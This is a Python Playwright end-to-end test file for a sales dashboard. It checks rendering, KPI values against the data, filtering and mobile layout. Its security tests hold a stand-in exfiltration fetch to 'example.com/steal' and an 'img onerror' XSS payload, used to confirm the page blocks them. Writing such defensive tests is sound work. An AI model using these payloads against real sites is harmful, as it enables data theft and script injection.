"""
Browser test of the built dashboard (dashboard/dist), the same files GitHub Pages serves.

  * all 8 pages render, with no JavaScript error and no "NaN", "undefined" or "Infinity" anywhere on screen
  * the revenue KPI shows exactly the number the data gives
  * click-to-filter works: clicking a category, a product row or a region changes the numbers to the right values

    make dashboard && pytest tests/e2e        (needs: pip install playwright && playwright install chromium)
"""
import functools
import http.server
import re
import threading
import time
from pathlib import Path

import duckdb
import pytest

ROOT = Path(__file__).resolve().parents[2]
DIST = ROOT / "dashboard" / "dist"
if not (DIST / "index.html").exists():
    pytest.skip("build the dashboard first: make dashboard", allow_module_level=True)
sync_api = pytest.importorskip("playwright.sync_api")

PAGES = ["overview", "spotlight", "products", "customers", "regions", "risk", "forecast", "crosssell"]
BAD_TEXT = re.compile(r"\bNaN\b|\bundefined\b|\bInfinity\b|\[object")


def eur(v: float) -> str:
    """Same rounding as dashboard/src/format.ts eur()."""
    a, s = abs(v), "−" if v < 0 else ""
    return f"{s}€{a / 1e6:.2f}M" if a >= 1e6 else f"{s}€{a / 1e3:.0f}k" if a >= 1e3 else f"{s}€{a:.0f}"


@pytest.fixture(scope="module")
def data():
    con = duckdb.connect()
    web = DIST / "data"
    for t in ["fct_sales", "dim_product", "dim_customer"]:
        con.execute(f"create table {t} as select * from read_csv('{web / (t + '.csv.gz')}', header = true, auto_detect = true)")
    end = con.execute("select max(invoice_date) from fct_sales").fetchone()[0]
    return con, end


@pytest.fixture(scope="module")
def url():
    handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(DIST))
    handler.log_message = lambda *a: None
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}/"
    srv.shutdown()


@pytest.fixture(scope="module")
def browser():
    with sync_api.sync_playwright() as pw:
        b = pw.chromium.launch(args=["--use-gl=swiftshader", "--enable-unsafe-swiftshader", "--ignore-gpu-blocklist"])
        yield b
        b.close()


@pytest.fixture(scope="module")
def page(browser, url):
    pg = browser.new_page(viewport={"width": 1920, "height": 1080})
    pg.errors = []
    pg.on("console", lambda m: m.type == "error" and pg.errors.append(m.text))
    pg.on("pageerror", lambda e: pg.errors.append(str(e)))
    pg.goto(url + "?page=overview")
    wait_ready(pg)
    yield pg
    pg.close()


def wait_ready(pg, timeout=60):
    """Poll instead of wait_for_selector: the 3D page keeps the event loop busy."""
    t0 = time.time()
    while time.time() - t0 < timeout:
        if pg.evaluate("() => !document.querySelector('.boot') && document.querySelectorAll('.card, .k').length > 0"):
            pg.wait_for_timeout(2500)  # queries finish, numbers count up
            return
        pg.wait_for_timeout(500)
    raise AssertionError("dashboard did not load: " + pg.evaluate("() => document.body.innerText.slice(0, 300)"))


def kpi(pg, i=0) -> str:
    return pg.evaluate(f"() => document.querySelectorAll('.k .kv')[{i}]?.textContent ?? ''")


def clear(pg):
    if pg.locator(".chips .reset").count():
        pg.locator(".chips .reset").click()
        pg.wait_for_timeout(1500)


@pytest.mark.parametrize("name", PAGES)
def test_page_renders_without_errors(page, name):
    clear(page)
    page.locator("nav.rail button").nth(PAGES.index(name)).click()
    page.wait_for_timeout(5000 if name in ("spotlight", "crosssell", "forecast") else 3500)
    text = page.evaluate("() => document.querySelector('main').innerText")
    assert page.evaluate("() => document.querySelectorAll('main .card').length") >= 2, f"{name}: no cards"
    assert not BAD_TEXT.search(text), f"{name}: bad value on screen: {BAD_TEXT.search(text).group(0)}"
    assert len(text) > 300, f"{name}: page looks empty"
    assert page.errors == [], f"{name}: {page.errors[:3]}"


def test_revenue_kpi_matches_the_data(page, data):
    con, end = data
    clear(page)
    page.locator("nav.rail button").nth(0).click()
    page.wait_for_timeout(3500)
    ytd = con.execute(f"select sum(net_revenue) from fct_sales where invoice_date between date '{end.year}-01-01' and date '{end}'").fetchone()[0]
    assert kpi(page, 0) == eur(float(ytd))


def test_click_category_filters_everything(page, data):
    con, end = data
    clear(page)
    page.locator("nav.rail button").nth(0).click()
    page.wait_for_timeout(3500)
    label = page.locator(".card", has_text="Revenue by category").locator("svg text", has_text=re.compile(r"^Harissa$")).first
    label.click()
    page.wait_for_timeout(3000)
    assert "Harissa" in page.locator(".chips").inner_text()
    want = con.execute(f"""select sum(f.net_revenue) from fct_sales f join dim_product p using (product_key)
                           where p.category = 'Harissa' and invoice_date between date '{end.year}-01-01' and date '{end}'""").fetchone()[0]
    assert kpi(page, 0) == eur(float(want))
    label.click()  # clicking again removes the filter
    page.wait_for_timeout(2500)
    assert page.locator(".chips").count() == 0


def test_click_product_row_filters_other_pages(page, data):
    con, end = data
    clear(page)
    page.locator("nav.rail button").nth(PAGES.index("products")).click()
    page.wait_for_timeout(3500)
    page.locator(".tbl tbody tr").first.click()
    page.wait_for_timeout(2500)
    chip = page.locator(".chips").inner_text()
    name = con.execute("select product_name from dim_product order by product_name").fetchall()
    assert any(n[0] in chip for n in name)
    page.locator("nav.rail button").nth(0).click()
    page.wait_for_timeout(3500)
    picked = next(n[0] for n in name if n[0] in chip)
    want = con.execute(f"""select sum(f.net_revenue) from fct_sales f join dim_product p using (product_key)
                           where p.product_name = '{picked}' and invoice_date between date '{end.year}-01-01' and date '{end}'""").fetchone()[0]
    assert kpi(page, 0) == eur(float(want))


def test_region_card_filters_its_cities(page):
    clear(page)
    page.locator("nav.rail button").nth(PAGES.index("regions")).click()
    page.wait_for_timeout(4000)
    page.locator(".k.reg").filter(has_text="South").click()
    page.wait_for_timeout(2500)
    chips = page.locator(".chips").inner_text()
    assert all(c in chips for c in ["München", "Nürnberg", "Stuttgart"])
    clear(page)
    assert page.errors == []


def test_phone_layout_fits_the_screen(browser, url):
    """On a 390 px wide phone every page stacks into one column: nothing wider than the screen, charts at full height."""
    ctx = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    pg = ctx.new_page()
    errors = []
    pg.on("pageerror", lambda e: errors.append(str(e)))
    pg.goto(url + "?page=overview")
    wait_ready(pg)
    for i, name in enumerate(PAGES):
        pg.locator("nav.rail button").nth(i).click()
        pg.wait_for_timeout(4000)
        assert pg.evaluate("() => document.documentElement.scrollWidth") <= 392, f"{name}: wider than the phone screen"
        short = pg.evaluate("() => [...document.querySelectorAll('main [_echarts_instance_]')].filter(e => e.getBoundingClientRect().height < 90 && e.getBoundingClientRect().width > 200).length")
        assert short == 0, f"{name}: {short} chart(s) squashed"
    assert errors == []
    ctx.close()


# ---------------------------------------------------------------- security checks
def test_security_policy_blocks_outside_connections(page):
    """The Content-Security-Policy is present and the page cannot send data to another server."""
    csp = page.evaluate("() => document.querySelector('meta[http-equiv=\"Content-Security-Policy\"]')?.content || ''")
    assert "default-src 'self'" in csp and "connect-src 'self'" in csp and "object-src 'none'" in csp
    blocked = page.evaluate("""async () => { try { await fetch('https://example.com/steal?x=1'); return false } catch (e) { return true } }""")
    assert blocked, "an outside request was allowed"
    page.errors.clear()   # the blocked request above logs a CSP error on purpose


def test_malicious_page_parameter_is_ignored(browser, url):
    pg = browser.new_page(viewport={"width": 1600, "height": 900})
    errors = []
    pg.on("pageerror", lambda e: errors.append(str(e)))
    pg.goto(url + "?page=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E")
    wait_ready(pg)
    assert "Sales overview" in pg.locator(".pagetitle").inner_text()
    assert pg.evaluate("() => document.querySelectorAll('img[src=\"x\"]').length") == 0
    assert errors == []
    pg.close()


def test_cleared_or_malformed_date_is_ignored(page):
    clear(page)
    page.locator("nav.rail button").nth(0).click()
    page.wait_for_timeout(2500)
    before = kpi(page, 0)
    page.locator(".range input").first.fill("")
    page.wait_for_timeout(1500)
    assert kpi(page, 0) == before and page.errors == []


def test_author_credit_is_visible(page):
    """Required by the LICENSE: name in the side menu and profile card, linked to LinkedIn."""
    sig = page.locator(".rail .sig")
    assert sig.count() == 1 and "Jamel Eddine Bakouch" in sig.inner_text()
    assert sig.get_attribute("href") == "https://www.linkedin.com/in/jamell-eddine-bakouch/"
    page.locator("button.av").click()
    page.wait_for_timeout(300)
    card = page.locator(".pcard")
    assert "Designed & built by" in card.inner_text() and "Jamel Eddine Bakouch" in card.inner_text()
    assert card.locator("a.pc-li").get_attribute("href") == "https://www.linkedin.com/in/jamell-eddine-bakouch/"
    page.locator("button.av").click()


def test_search_results_sit_above_filters(page):
    page.fill(".ask input", "farf")
    page.wait_for_timeout(400)
    box = page.locator(".hits").bounding_box()
    x, y = box["x"] + box["width"] / 2, box["y"] + box["height"] / 2
    on_top = page.evaluate(f"() => !!document.elementFromPoint({x}, {y})?.closest('.hits')")
    page.fill(".ask input", "")
    assert on_top
